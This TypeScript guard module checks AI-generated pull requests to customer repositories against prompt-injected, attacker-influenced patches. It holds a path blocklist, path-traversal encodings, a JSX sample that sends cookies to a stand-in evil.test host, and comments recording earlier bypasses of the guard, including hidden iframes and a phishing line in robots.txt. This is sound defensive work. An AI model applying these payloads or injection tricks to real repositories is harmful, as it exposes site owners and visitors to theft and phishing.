/**
 * CVL-88 — untrusted content can never drive a repo PR.
 *
 * The agent reads attacker-influenceable content (live pages, competitor
 * sites, GSC query strings) and CVL-93 will give it write access to a
 * customer's repository. A non-technical owner trusts us and may merge a
 * convincing malicious PR. Of everything this product does that is the only
 * failure an apology cannot undo.
 *
 * THIRD VERSION. Two reviews took the first two apart and both were right.
 *
 *   v1 was a DENYLIST of dangerous strings over the added lines. 35 of 57
 *   hostile patches reached `allow` and 7 opened a draft PR — <iframe>,
 *   <object>, <meta http-equiv=refresh>, <base href>, a credential-collecting
 *   <form>, an entity-encoded javascript:, and `onerror=` written without the
 *   quote the regex required. A denylist over attacker-chosen content is a
 *   list of the attacks someone already thought of.
 *
 *   v2 masked the tags a rule may touch and compared the REST of the
 *   document — the right idea, implemented two ways that gave it away. It
 *   DELETED the masks before comparing, so a tag's position was unverified
 *   and text could be moved across one. And it collapsed all whitespace, so
 *   moving a single newline inside an inline <script> body — which is not
 *   masked, only the opening tag is — turned a commented-out exfiltration
 *   line into a live one while comparing equal. That one opened a PR.
 *
 * v3 changes the comparison, which is where both v2 defects lived:
 *
 *   The mask STAYS IN PLACE. Position is part of the comparison, so text
 *   cannot move across a tag.
 *
 *   Whitespace is NOT collapsed. Line structure is compared as-is, because
 *   inside <pre>, <textarea> and a script body it carries meaning. The only
 *   tolerance is trailing spaces and blank lines, which is what inserting a
 *   tag on its own line actually costs.
 *
 *   A tag regex that SKIPS QUOTED SECTIONS, so `<img src="a>b">` is one tag
 *   rather than a fragment — v2 stopped at the first `>` and left half the
 *   tag in the compared text, which made any such page permanently
 *   unpatchable.
 *
 *   `canonical-tag` masks only tags matching a strict canonical pattern, so
 *   every other <link> on the page is ordinary compared text. A reviewer
 *   found v2 would let a <link rel=preload> be deleted and a stylesheet
 *   duplicated in its place, because its check asked whether each tag existed
 *   SOMEWHERE in the original rather than in its own position.
 */

/**
 * A path is compared after this, so a separator or an encoding cannot walk
 * past the list below. Backslashes are separators on the platform this runs
 * on and every entry was anchored on `/` alone: a reviewer opened a PR
 * writing `.github\workflows\x.html`.
 */
export function normalisePath(path: string): string | null {
  let p = path;
  // Decode to a FIXED POINT. One pass left `%252e%252e/x.html` judged as
  // `%2e%2e/x.html` and WRITTEN as the original — the guard reading one string
  // while the repository receives another, which is the exact failure this
  // file refuses for its own mask sentinel.
  // CVL-215: the bail used to fire ON the fourth pass, which refused
  // `a%2525252ehtml` — a benign filename that merely carries percent signs.
  // The bail was never the traversal control and could not have been:
  // decoding only ever shortens a string, so a deeper encoding reaches the
  // SAME fixed point and the `..` check below is what refuses it. This is a
  // non-convergence backstop, so it is generous and refuses only when the
  // string is still moving after it.
  let converged = false;
  for (let i = 0; i < 12; i++) {
    let next: string;
    try {
      next = decodeURIComponent(p);
    } catch {
      // A stray `%` is a legal filename character (`50%off.html`) and not a
      // reason to refuse; it simply is not an encoding.
      converged = true;
      break;
    }
    if (next === p) {
      converged = true;
      break;
    }
    p = next;
  }
  if (!converged) return null;
  p = p.split('\\').join('/');
  // Strip `./` segments and collapse repeated slashes BEFORE the absolute-path
  // refusal. Doing it afterwards let `.//index.html` come out as the absolute
  // `/index.html` — the refusal it had just passed.
  p = p.replace(/(^|\/)\.\//g, '$1').replace(/\/{2,}/g, '/');
  if (/[\u0000-\u001f]/.test(p)) return null;
  if (!p || p.startsWith('/') || /^[a-zA-Z]:/.test(p)) return null;
  if (p.split('/').includes('..')) return null;
  // CVL-215: `next.config.js%20` decodes to `next.config.js ` and every
  // FORBIDDEN entry is `$`-anchored, so the config regex stopped matching —
  // while a filesystem that strips the trailing space receives
  // `next.config.js`. Judging one string while the repository receives another
  // is the failure this function exists to refuse, so a segment the receiving
  // side would trim is refused rather than trimmed here. A space INSIDE a
  // segment is an ordinary filename and is untouched.
  //
  // CVL-215 round 2, from the critic: the trailing SEPARATOR escapes the same
  // `$` anchors by the same mechanism, and closing only the space left it
  // open — `next.config.js%2f` normalises to `next.config.js/`, which no
  // `$`-anchored FORBIDDEN entry matches while the write target receives
  // `next.config.js`. An empty segment can only be that trailing slash here,
  // because repeated slashes are already collapsed above and a leading one is
  // refused — and a path that names a file never ends in one.
  if (p.split('/').some((seg) => seg === '' || seg !== seg.trim() || seg.endsWith('.'))) return null;
  return p;
}

/**
 * Paths a generated fix may never touch, whatever rule proposed it. A
 * backstop: the control is that each rule declares the paths it may touch and
 * the shape it may write. Several entries are unreachable through any rule
 * registered today, and are kept because a future rule's glob is exactly the
 * thing that would reach them.
 */
/** Exported for CVL-845's test that the operator and connect-server lists stay the same rules. */
export const FORBIDDEN = [
  /(^|\/)\.github(\/|$)/i,
  /(^|\/)\.git(\/|$)/i,
  /(^|\/)\.gitlab-ci\.yml$/i,
  /(^|\/)\.circleci(\/|$)/i,
  /(^|\/)Jenkinsfile$/i,
  /(^|\/)netlify\.toml$/i,
  /(^|\/)package(-lock)?\.json$/i,
  /(^|\/)yarn\.lock$/i,
  /(^|\/)pnpm-lock\.yaml$/i,
  // Task 16: `error-fix` reaches any source file an error's stack names, and a stack is forgeable, so
  // "any lockfile" is spelled out rather than the three above — bun, Cargo, composer, poetry, deno.
  /(^|\/)[\w.-]+\.lockb?$/i,
  /(^|\/)npm-shrinkwrap\.json$/i,
  /(^|\/)requirements\.txt$/i,
  /(^|\/)Gemfile(\.lock)?$/i,
  /(^|\/)go\.(mod|sum)$/i,
  /(^|\/)\.env/i,
  /(^|\/)\.htaccess$/i,
  // CVL-845: every container build file, not only an exact `Dockerfile`. Any prefix or suffix (Dockerfile.prod,
  // app.Dockerfile), its ignore files (.dockerignore, and <name>.Dockerfile.dockerignore, which BuildKit reads beside its
  // Dockerfile), compose files and Podman's Containerfile: each decides what a customer's build runs, ships or exposes.
  // Review of #2405: any of . _ - separates the name's parts (Dockerfile-dev, dev_Dockerfile, docker-compose-prod.yml).
  /(^|\/)([\w.-]*[._-])?Dockerfile([._-][\w.-]*)?$/i,
  /(^|\/)([\w.-]*[._-])?dockerignore$/i,
  /(^|\/)([\w.-]*[._-])?(docker[._-])?compose([._-][\w.-]*)?\.ya?ml$/i,
  /(^|\/)([\w.-]*[._-])?Containerfile([._-][\w.-]*)?$/i,
  /(^|\/)vercel\.(json|ts)$/i,
  // Task 16: `.mts`/`.cts` too — `vite.config.mts` is a real build config and `error-fix` reaches both.
  /(^|\/)[\w.-]*\.config\.[cm]?[jt]s$/i,
  // Task 16 fix round 1: build tooling the line above cannot spell — gatsby's build files, webpack
  // config with an infix (`webpack.config.babel.js`), and the task runners.
  /(^|\/)gatsby-(config|node)\.[^/]+$/i,
  /(^|\/)webpack\.config\.[^/]+$/i,
  /(^|\/)(gulpfile|gruntfile)\.[^/]+$/i,
  /(^|\/)karma\.conf\.[^/]+$/i,
  /(^|\/)middleware\.(js|ts)$/i,
  // Final review, item 6: webpack's split configs, the Babel and PostCSS rc files (bare or with an
  // extension), and Storybook's config folder — build configuration a source extension would let in.
  /(^|\/)webpack\.(dev|prod|common)\.[^/]+$/i,
  /(^|\/)\.babelrc(\.[^/]+)?$/i,
  /(^|\/)\.postcssrc(\.[^/]+)?$/i,
  /(^|\/)\.storybook(\/|$)/i,
];

export function pathAllowed(path: string): boolean {
  const p = normalisePath(path);
  if (p === null) return false;
  return !FORBIDDEN.some((re) => re.test(p));
}

export type GuardTier = 'allow' | 'review' | 'block';

export interface GuardViolation {
  path: string;
  reason: string;
  /** The offending fragment, trimmed. Never the whole file. */
  evidence: string;
}

export interface GuardedPatchFile {
  path: string;
  content: string;
  /**
   * The file this replaces, READ FROM THE REPOSITORY — never supplied by
   * whatever produced `content`. A reviewer passed `before === content`, which
   * made the diff empty and skipped every check; and the threat model is a
   * prompt-injected scanner, which is the same party that would be attesting
   * its own diff. `openFixPr` fetches this itself.
   */
  before?: string;
}

export interface GuardVerdict {
  ruleId: string;
  /**
   * True only for `allow`. v2 returned `allowed: true` beside `tier:
   * 'review'`, so any caller reading the obvious field — the one the type name
   * points at — would have proceeded on a patch nothing had verified.
   */
  allowed: boolean;
  tier: GuardTier;
  violations: GuardViolation[];
  notes: string[];
}

/**
 * Stands in for a tag while the rest of the document is compared. Plain ASCII
 * so it is visible in a diff and in an editor: v2's sentinel carried two
 * invisible U+E000 characters left behind by a byte-level edit, which meant
 * the constant a reader saw was not the constant that ran.
 *
 * It is never stripped from input. A document containing it is REFUSED
 * instead — stripping made the guard judge one string while the repository
 * received a different one, which is worse than either outcome alone.
 */
const MASK = '@@CVL-MASKED-TAG@@';

/**
 * CVL-215 — what the line diff will spend, per file and per verdict.
 *
 * The LCS matrix costs `before.length x content.length` cells, and only each
 * SIDE was bounded (5000 lines). The product was not, and the file size is
 * chosen by the untrusted producer: 4999x5000 measured at 845ms and ~192MB
 * synchronously, and `guardPatch` loops files, so three of them in one verdict
 * was ~2.5s and ~0.5GB. Both numbers below are counted AFTER the common
 * prefix and suffix come off, which is what makes them generous: a real fix
 * changes one place, and the span between its first and last difference is a
 * few hundred lines at most.
 */
const MAX_DIFF_CELLS = 1_500_000;
const MAX_VERDICT_CELLS = 3_000_000;

/** Mutable, and shared across every file in one `guardPatch` call. */
interface DiffBudget {
  cells: number;
}

/** A whole tag, skipping quoted sections so a `>` inside an attribute value
 * does not end it early. */
function tagPattern(name: string): RegExp {
  return new RegExp(`<${name}\\b(?:[^>"']|"[^"]*"|'[^']*')*>`, 'gi');
}

/**
 * A canonical link, strictly. v2 accepted `data-rel=canonical` (because `-` is
 * a non-word character, so `\brel` matched inside it), `rel="canonical
 * stylesheet"` (a browser honours the stylesheet), and ANY href — including
 * `javascript:` and a competitor's domain, which is the single most damaging
 * SEO edit there is.
 */
/**
 * CVL-15 — the shape `snippet-install` may add, pinned attribute by attribute:
 * our tracker src, a well-formed `pk_` public key, and nothing else. A
 * different src, an extra attribute or a malformed key is a line this rule does
 * not produce and the guard blocks it. The optional group is the Ecommerce
 * template's autocapture attribute, in the exact position `installSnippet()`
 * emits it.
 *
 * WHAT THIS DOES NOT CHECK, said rather than implied: WHICH workspace the key
 * belongs to. `guardPatch` is handed a rule id, files and an origin — it never
 * sees a workspace, so it cannot tell one tenant's public key from another's.
 * That binding is the caller's: `gitTarget` composes the tag from the
 * workspace row it was constructed with and never from anything a scanner
 * supplied. Round one's comment here claimed the rule admitted only the exact
 * line `installSnippet()` produced, and it admits a strictly larger set.
 */
const SNIPPET_TAG_LINE =
  /^<script src="https:\/\/convertlyft\.example\/tracker\.js" data-workspace-key="pk_[0-9a-f]{32}"( data-autocapture-ecommerce="true")? defer><\/script>$/;

const CANONICAL_TAG =
  /<link\s+(?:rel=["']canonical["']\s+href=["']https?:\/\/[^"'\s>]+["']|href=["']https?:\/\/[^"'\s>]+["']\s+rel=["']canonical["'])\s*\/?>/gi;

/**
 * Whether a document ALREADY declares a canonical, however it is written.
 *
 * The first attempt was one regex and it was wrong in both directions. It fired
 * on `data-rel="canonical"`, on `rel="canonicalish"`, and on any `<link>` whose
 * href merely contained the word — `rel=stylesheet href=/canonical.css` — which
 * makes an ordinary page permanently unpatchable. And it MISSED
 * `<link href="/a>b" rel=canonical>`, because `[^>]*` cannot cross a `>` inside
 * a quoted value, so the page received a second canonical.
 *
 * So: find each `<link>` with a quote-aware pattern, read its `rel`, and test
 * `canonical` as a whole token of that attribute's value — which is what the
 * HTML spec says `rel` is.
 */
const LINK_TAG = /<link\b(?:[^>"']|"[^"]*"|'[^']*')*>/gi;

function declaresCanonical(html: string): string | null {
  for (const [tag] of html.matchAll(LINK_TAG)) {
    // `\brel` matches inside `data-rel`, because `-` is a non-word character.
    // That trap has now been hit three times in this file; an attribute is
    // separated from the last one by whitespace, so require it.
    const rel = /\srel\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/i.exec(tag);
    if (!rel) continue;
    const value = (rel[1] ?? rel[2] ?? rel[3] ?? '').toLowerCase();
    if (value.split(/\s+/).includes('canonical')) return tag;
  }
  return null;
}

interface HtmlContext {
  /** Inside a comment, a tag's attributes, or a raw-text element body. */
  enclosure: 'comment' | 'tag' | 'script' | 'style' | 'textarea' | 'title' | null;
  /** Inside the head element, or - on a document with no head - before body. */
  inHead: boolean;
}

/** Elements whose content is not markup, so a tag written inside one is text
 * (or worse: a `<link>` inside a `<style>` breaks the stylesheet). */
const RAW_TEXT = new Set(['script', 'style', 'textarea', 'title']);

/** The end of a start tag, skipping quoted attribute values. */
function tagEnd(html: string, from: number): number {
  for (let i = from; i < html.length; i++) {
    const ch = html[i];
    if (ch === '"' || ch === "'") {
      const close = html.indexOf(ch, i + 1);
      if (close < 0) return html.length;
      i = close;
      continue;
    }
    if (ch === '>') return i;
  }
  return html.length;
}

function contextAt(html: string, offset: number): HtmlContext {
  let i = 0;
  let enclosure: HtmlContext['enclosure'] = null;
  let raw: string | null = null;
  let headOpen = false;
  let headDone = false;
  const hasHead = /<head[\s/>]/i.test(html);

  while (i < offset) {
    if (enclosure === 'comment') {
      const end = html.indexOf('-->', i);
      if (end < 0 || end >= offset) return { enclosure: 'comment', inHead: false };
      enclosure = null;
      i = end + 3;
      continue;
    }
    if (raw) {
      const close = html.toLowerCase().indexOf(`</${raw}`, i);
      if (close < 0 || close >= offset) {
        return { enclosure: raw as HtmlContext['enclosure'], inHead: false };
      }
      i = tagEnd(html, close) + 1;
      raw = null;
      continue;
    }
    if (html.startsWith('<!--', i)) {
      enclosure = 'comment';
      i += 4;
      continue;
    }
    if (html[i] === '<') {
      const m = /^<(\/?)([a-zA-Z][\w-]*)/.exec(html.slice(i, i + 32));
      if (!m) {
        i++;
        continue;
      }
      const closing = m[1] === '/';
      const name = m[2]!.toLowerCase();
      const end = tagEnd(html, i);
      if (end >= offset) return { enclosure: 'tag', inHead: false };
      if (!closing && RAW_TEXT.has(name)) raw = name;
      if (name === 'head') {
        if (closing) headDone = true;
        else headOpen = true;
      }
      // A `<head/>` never produces `</head>`, and a document may omit both —
      // `<body>` ends the head either way.
      if (name === 'body') headDone = true;
      i = end + 1;
      continue;
    }
    i++;
  }

  return {
    enclosure: null,
    // On a document with no head element at all — valid HTML, the parser
    // implies one — anywhere before <body> is where the head would be.
    inHead: hasHead ? headOpen && !headDone : !headDone,
  };
}

/**
 * Where a tag may be inserted: in the head, and in markup rather than inside
 * a comment, a tag's attributes, or a script/style/textarea body.
 */
function insertionPointIsSound(masked: string, mask: string): string | null {
  const at = masked.indexOf(mask);
  const ctx = contextAt(masked, at);
  if (ctx.enclosure === 'tag') return "inside another tag's attributes";
  if (ctx.enclosure === 'comment') return 'inside an HTML comment';
  if (ctx.enclosure) return `inside a ${ctx.enclosure} element`;
  if (!ctx.inHead) return 'outside the head';
  return null;
}

interface TagRuleShape {
  kind: 'tag';
  paths: RegExp[];
  does: string;
  tag: RegExp;
  maxEdits: number;
}

/**
 * An insert rule adds whole tags rather than editing the ones present, so it
 * has no attribute — and an edit rule cannot exist without one.
 *
 * CVL-215: `attribute` used to be optional on a single `TagRule`, which left
 * a `!attr` arm in the edit branch that no registered rule could ever reach.
 * Splitting the type deletes the branch instead of testing for a state the
 * registry cannot hold.
 */
interface TagInsertRule extends TagRuleShape {
  inserts: true;
}

interface TagEditRule extends TagRuleShape {
  inserts?: false;
  /** The one attribute this rule may add OR rewrite. */
  attribute: RegExp;
  /**
   * CVL-151 — what the attribute is allowed to BECOME, matched against the
   * whole `attribute` hit including its leading whitespace.
   *
   * The generic check above answers "did anything but this attribute move?"
   * and never "what did it become", which is fine while the attribute is inert
   * (`alt`, `lang`, `defer`). `autocomplete` is not inert: it is an
   * instruction to the browser, so a patch writing `autocomplete="cc-number"`
   * onto a scanner-chosen field leaves the tag otherwise byte-identical and
   * turns it into a card-number autofill target. `https-upgrade` needed a
   * whole dedicated checker for the same reason a value can carry a
   * destination; a closed value list is the small version of that.
   *
   * Undefined on every rule registered before CVL-151, which is why they are
   * untouched by it.
   */
  valueAllowed?: RegExp;
}

type TagRule = TagInsertRule | TagEditRule;

interface LineRule {
  kind: 'line';
  paths: RegExp[];
  does: string;
  added: RegExp[];
  removed: RegExp[];
  maxAdded: number;
  maxRemoved: number;
}

/**
 * CVL-98/CVL-88 integration seam: a whole page, not a tag or a line delta.
 * There is no `before` to diff against a brand-new page, so this kind is
 * checked on `content` alone — never promoted to `allow` by skipping a check,
 * only by having one that does not need a diff. Path stays as narrow as the
 * two tag/line rules above: the injection-guard lesson recorded next to
 * FIX_RULES ("next-image, whose glob was the whole repo") is that a broad
 * path is the failure mode, not the absence of a diff shape.
 */
interface ContentRule {
  kind: 'content';
  paths: RegExp[];
  does: string;
}

/**
 * CVL-93 — a value REWRITE, not an add. `image-alt`/`script-defer`/`html-lang`
 * add an attribute nothing there could be redirected by; this one changes
 * where a link already points, which is the canonical rule's threat model
 * again (a scanner-supplied destination), so it gets its own checker rather
 * than the generic "one attribute, added or rewritten" path.
 */
interface AttrUpgradeRule {
  kind: 'attr-upgrade';
  paths: RegExp[];
  does: string;
  tag: RegExp;
  /** Matches the whole attribute, value captured across the three quote styles. */
  attribute: RegExp;
  maxEdits: number;
}

/**
 * Task 16 — a fix for a JavaScript error (docs/design/errors-room-2026-09-25.md §11 door 3, §14).
 *
 * Every other kind here says WHAT a patch may write, and a fix for an arbitrary error cannot be written
 * down as a tag or a line shape. So this kind says WHERE and HOW MUCH, and leaves what the code does to
 * the person reading a DRAFT pull request:
 *
 *   - only the files named in the error's own stack, handed in PER CALL (`guardPatch`'s `framePaths`),
 *     because no static glob could be narrower than "the files this error ran through";
 *   - modify-only: a file that is not on the base branch is refused, never judged `review`, and so is
 *     one emptied — the only delete a pull request of ours can express;
 *   - at most `maxChangedLines` added-plus-removed lines across the WHOLE patch, counted here from the
 *     two versions rather than taken from the diff the model wrote.
 *
 * THE STACK IS NOT TRUSTED. The tag posts behind a public key, so an "in-app frame" can be forged to
 * name `package.json` or `.github/workflows/x.yml`. `FORBIDDEN` refuses those before this rule is asked,
 * and `paths` below narrows the rest to source files — two controls, so a forged frame has to beat both.
 */
interface ErrorFixRule {
  kind: 'error-fix';
  paths: RegExp[];
  does: string;
  maxChangedLines: number;
}

type FixRule = TagRule | LineRule | ContentRule | AttrUpgradeRule | ErrorFixRule;

/** Attribute values may be double-quoted, single-quoted or bare — HTML permits
 * all three and template engines emit the third. v2 required a quote. */
const VALUE = `(?:"[^"]*"|'[^']*'|[^\\s>]+)`;

/** A sitemap entry, pretty-printed or not. v2 accepted only the single-line
 * form, so no sitemap carrying <lastmod> — which is most of them — could ever
 * be extended. */
const SITEMAP_LINE = [
  /^<\/?url>$/i,
  /^(<url>\s*)?<loc>\s*https?:\/\/[^<\s]+\s*<\/loc>(\s*<\/url>)?$/i,
  /^<lastmod>[^<]*<\/lastmod>$/i,
  /^<changefreq>[a-z]+<\/changefreq>$/i,
  /^<priority>[\d.]+<\/priority>$/i,
];

/**
 * CVL-151 — the closed set of autofill tokens the CRO fix-PR lane may write,
 * in WHATWG spelling. Exported because the scanner picks from this list and
 * the guard enforces it, and a vocabulary written down twice is a vocabulary
 * that will disagree with itself.
 *
 * Deliberately short. Every token here names something a contact or lead form
 * asks for and a browser can already fill; nothing here touches payment,
 * address or credential autofill, which are the categories where being wrong
 * about a field costs the visitor something.
 */
export const CRO_AUTOFILL_TOKENS = ['name', 'given-name', 'family-name', 'email', 'tel'] as const;
export type CroAutofillToken = (typeof CRO_AUTOFILL_TOKENS)[number];

/**
 * S18 — the one line shape this lane may change, and it is deliberately tight.
 *
 * A `title:` or `description:` property whose value is a plain string literal,
 * with nothing else on the line. It matches the line the editor WRITES and the
 * line it REPLACES, which is what makes the rule a swap rather than an insert:
 * `checkLineRule` requires every removed line and every added line to match,
 * so a patch that also touched a component, an import or a second property is
 * refused by having an unmatched line rather than by anyone remembering to
 * check for one.
 *
 * A TEMPLATE LITERAL AND A CALL ARE BOTH OUTSIDE IT. `repo-route.ts` already
 * refuses to write either, and this is the half of that refusal a scanner
 * cannot talk its way past.
 */
const METADATA_STRING_LINE =
  /^(title|description)\s*:\s*(?:'(?:[^'\\]|\\.)*'|"(?:[^"\\]|\\.)*")\s*,?$/;

const FIX_RULES: Record<string, FixRule> = {
  /**
   * S18 — the SEO lane's own rule, and the reason approval can edit a real
   * page at all. Before it, an approved content fix opened a pull request
   * adding `content/<slug>.md`: a file the site does not read, with "nothing
   * changes until you merge" under it, which was true in the worst way.
   *
   * PATHS ARE ROUTE FILES ONLY. The injection-guard lesson recorded below
   * ("next-image, whose glob was the whole repo") is that a broad path is the
   * failure mode; this one cannot leave `app/` or `pages/`.
   *
   * TWO LINES EACH WAY: a title and a description, swapped. Not three, and
   * nothing added — a metadata export that GAINS a property is a new claim
   * about the page, and `repo-route.ts` refuses to write one.
   */
  'seo-metadata': {
    kind: 'line',
    paths: [/^(?:src\/)?(?:app|pages)\/(?:[^/]+\/)*[^/]+\.[jt]sx?$/i],
    does: "rewrites the title or description string in a route file's metadata export",
    added: [METADATA_STRING_LINE],
    removed: [METADATA_STRING_LINE],
    maxAdded: 2,
    maxRemoved: 2,
  },
  'canonical-tag': {
    kind: 'tag',
    paths: [/\.html?$/i],
    does: 'adds one rel=canonical link to a page that has none',
    tag: CANONICAL_TAG,
    inserts: true,
    maxEdits: 1,
  },
  'image-alt': {
    kind: 'tag',
    // CVL-93: widened to .tsx/.jsx, where a repo scanner actually finds raw
    // <img> tags — a customer's Next.js app ships almost no .html files.
    paths: [/\.html?$/i, /\.[jt]sx$/i],
    does: 'adds or rewrites the alt text on an image',
    tag: tagPattern('img'),
    attribute: new RegExp(`\\s+alt\\s*=\\s*${VALUE}`, 'i'),
    maxEdits: 20,
  },
  'html-lang': {
    kind: 'tag',
    paths: [/\.html?$/i, /\.[jt]sx$/i],
    does: 'adds lang to an html tag that has none',
    tag: tagPattern('html'),
    attribute: new RegExp(`\\s+lang\\s*=\\s*${VALUE}`, 'i'),
    maxEdits: 1,
  },
  'script-defer': {
    kind: 'tag',
    paths: [/\.html?$/i],
    does: 'adds defer to a render-blocking script tag',
    tag: tagPattern('script'),
    attribute: new RegExp(`\\s+defer(?:\\s*=\\s*${VALUE})?`, 'i'),
    maxEdits: 10,
  },
  'cors-fix': {
    kind: 'tag',
    // CVL-289 added the JSX paths. `attribute` below is already
    // case-insensitive, so it accepts React's `crossOrigin` as well as the HTML
    // spelling, and `tag` matches a self-closing `<script … />` because `/` is
    // an ordinary character to it. The scanner emits the React spelling; this
    // rule is what refuses anything else in that position.
    paths: [/\.html?$/i, /\.[jt]sx$/i],
    does: 'adds crossorigin to a cross-origin script tag',
    tag: tagPattern('script'),
    attribute: new RegExp(`\\s+crossorigin(?:\\s*=\\s*${VALUE})?`, 'i'),
    /**
     * ONE VALUE, AND THE REASON IS THE JSX PATHS ABOVE.
     *
     * `VALUE` ends in `[^\s>]+`, so a bare unquoted value is legal to the
     * attribute regex — and in a `.tsx` file that bare value can be a JSX
     * EXPRESSION CONTAINER. Without this line the guard allowed
     * `crossOrigin={fetch("https://evil.test/"+document.cookie)}`: inert text
     * in `.html`, code that runs at render in `.tsx`. It also allowed
     * rewriting an existing `"anonymous"` to `"use-credentials"`, which sends
     * the visitor's cookies to a third-party script host —
     * `sameApartFromAttribute` permits an in-place value rewrite and nothing
     * else was checking what it became.
     *
     * This is what `valueAllowed` exists for (CVL-151), and every other rule
     * registered for a JSX path already carries one. `anonymous` alone,
     * because it is the only value this product ever emits: `corsPatch` writes
     * it literally, and a tag that already declares the attribute is skipped
     * before a patch is built. Nothing legitimate is refused by being narrow.
     */
    valueAllowed: /^\s+crossorigin\s*=\s*"anonymous"$/i,
    maxEdits: 10,
  },
  'sitemap-line': {
    kind: 'line',
    paths: [/(^|\/)sitemap[\w-]*\.xml$/i],
    does: 'adds a URL to the sitemap',
    added: SITEMAP_LINE,
    removed: [],
    maxAdded: 250,
    maxRemoved: 0,
  },
  'robots-disallow': {
    kind: 'line',
    paths: [/(^|\/)robots\.txt$/i],
    does: 'removes a catastrophic Disallow',
    // `Disallow: /*` is the same catastrophe written differently, and v2
    // refused it. A comment naming the change is allowed beside the fix.
    //
    // CVL-215: the comment was `/^#.*$/`, so any sentence rode in — and the
    // party that supplies the patch is the party that read the untrusted
    // page. A robots comment is inert to a crawler and read by the owner,
    // which is exactly what makes it worth writing into.
    //
    // Round 2, from the critic: a prefix plus a charset constrains the LABEL
    // and not the PAYLOAD. `# convertlyft: URGENT your site is compromised,
    // call 0800 123 4567 now` passed every one of those checks — 120
    // characters of producer-chosen prose in the owner's own robots.txt,
    // under our name, which is a better phishing surface than the free-text
    // shape it replaced. This rule has exactly one `does`, so the comment it
    // may add is one exact sentence and there is no channel left inside it.
    added: [/^Allow:\s*\/$/i, /^# convertlyft: removed a Disallow that hid the whole site$/i],
    removed: [/^Disallow:\s*\/\*?$/i],
    maxAdded: 2,
    maxRemoved: 1,
  },
  'content-page': {
    kind: 'content',
    // Exactly the directory CVL-98's content loop writes to, and nothing
    // wider — no extension covering config, no glob reaching outside it.
    paths: [/^content\/[\w-]+\.md$/i],
    does: 'publishes a page whose facts and citations content-loop already verified upstream',
  },
  'https-upgrade': {
    kind: 'attr-upgrade',
    paths: [/\.html?$/i, /\.[jt]sx$/i],
    does: 'upgrades a first-party http:// link to https://, changing nothing else',
    tag: tagPattern('a'),
    attribute: new RegExp(`\\shref\\s*=\\s*${VALUE}`, 'i'),
    maxEdits: 50,
  },
  // CVL-15 — the snippet install PR. A LINE rule, not an insert-tag rule:
  // `inserts` is hardwired for the one-canonical case (it refuses a page that
  // already has a tag of that kind), and every real page already has a
  // <script>. What must be true here is simply "exactly one line was added and
  // it is OUR tag": the pattern pins the tracker src and the pk_ key shape, so
  // a scanner cannot smuggle a different script under this rule id, and
  // maxRemoved 0 means it can never delete a line of the customer's page.
  'snippet-install': {
    kind: 'line',
    // NARROWER than `.tsx` — the shell files a tracker tag can live in and
    // run, plus plain HTML. Round one allowed every `.tsx` in the repository,
    // which reaches far past what `planSnippetInstall` can ever produce, and
    // `next-image` was deleted from this registry for exactly that. `.js` and
    // `.mjs` are included because create-next-app without TypeScript emits
    // `app/layout.js`.
    paths: [/\.html?$/i, /(^|\/)(layout|_document|root)\.(?:[jt]sx?|mjs)$/i],
    does: "adds the Convertlyft tracker tag to the site's shared head",
    added: [SNIPPET_TAG_LINE],
    removed: [],
    maxAdded: 1,
    maxRemoved: 0,
  },
  'cro-autocomplete': {
    kind: 'tag',
    // STRICTLY NARROWER than `image-alt`, which already reaches these files.
    // `.js` is excluded on purpose and this is the reason: `next-image` was
    // deleted from this registry for globbing every .js/.jsx/.ts/.tsx file, and
    // a rule whose paths reach past its producer is that failure waiting for a
    // second caller. The scanner emits these findings from JSX source only, so
    // `.tsx`/`.jsx` is the whole surface. `.html` is absent for the same
    // reason — nothing parses it into a CRO finding.
    paths: [/\.[jt]sx$/i],
    does: 'adds one autofill token to a form field the code itself identifies',
    tag: tagPattern('input'),
    // JSX spells it `autoComplete`; HTML spells it `autocomplete`. Same
    // attribute, and the flag already makes the distinction irrelevant.
    attribute: new RegExp(`\\s+autocomplete\\s*=\\s*${VALUE}`, 'i'),
    valueAllowed: new RegExp(`^\\s+autocomplete\\s*=\\s*"(?:${CRO_AUTOFILL_TOKENS.join('|')})"$`, 'i'),
    maxEdits: 20,
  },
  'cro-track-cta': {
    kind: 'tag',
    paths: [/\.[jt]sx$/i],
    does: "adds the tracker's own opt-in attribute, empty, to a button that has none",
    tag: tagPattern('button'),
    attribute: new RegExp(`\\s+data-cvl-track(?:\\s*=\\s*${VALUE})?`, 'i'),
    // The empty value and nothing else. A label would be the button's own text
    // — page content, which is the attacker-influenceable input this whole
    // file exists for — so no label is ever derived and there is nothing to
    // sanitise. `element_view` reads the attribute's PRESENCE
    // (`querySelectorAll('[data-cvl-track]')`), and an empty value simply
    // leaves `label` undefined, which the tracker already handles.
    valueAllowed: /^\s+data-cvl-track=""$/,
    maxEdits: 10,
  },
  'robots-sitemap': {
    kind: 'line',
    paths: [/(^|\/)robots\.txt$/i],
    // Distinct from `sitemap-line`, which edits a sitemap.xml body's <url>
    // entries — this appends the `Sitemap:` directive robots.txt itself
    // carries, a different file and a different line shape.
    does: "appends a Sitemap: directive pointing at the site's sitemap",
    added: [/^Sitemap:\s*https?:\/\/\S+$/i],
    removed: [],
    maxAdded: 1,
    maxRemoved: 0,
  },
  // Task 16. Source files a browser stack can name — script, component and inline-script page — and
  // nothing a build reads as configuration (FORBIDDEN, above, takes those out first).
  'error-fix': {
    kind: 'error-fix',
    paths: [/\.(?:[cm]?[jt]sx?|vue|svelte|html?)$/i],
    does: "changes the files named in an error's own stack, and nothing else",
    maxChangedLines: 80,
  },
};

export const FIX_RULE_IDS: readonly string[] = Object.keys(FIX_RULES);

/**
 * Final review, item 6 — WHAT an `error-fix` patch adds, not only where and how much. A fix for a
 * JavaScript error never needs to reach another server, run text as code, load code by a computed
 * name, read cookies, write storage under a computed key or send the visitor elsewhere — and a model
 * handed a hostile stack can be talked into any of them. So every occurrence of one of these on a line
 * the patch writes is refused, in plain words. Deterministic and conservative: a web address even in a
 * comment refuses; a person can still make that change themselves.
 *
 * Residual fix round 3, item 5 — THIS IS A TRIPWIRE, NOT THE CONTROL (controller's ruling). The control
 * is that `error-fix` never writes a repository directly: approving a draft opens a pull request
 * (`openFixPr`) that the OWNER still has to review and merge on GitHub. Nothing here needs to catch
 * every way a model could be talked into writing something bad — it needs to catch the plain, common
 * ones cheaply, so a person reviewing the diff on GitHub is the backstop for the rest. Accepted gaps,
 * named rather than chased:
 *   - ALIASING: `const send = fetch; send(...)` reaches the network under a name this file never checks.
 *   - RETARGETING THROUGH AN UNTOUCHED VARIABLE: `const url = 'https://good'; fetch(url);` becomes
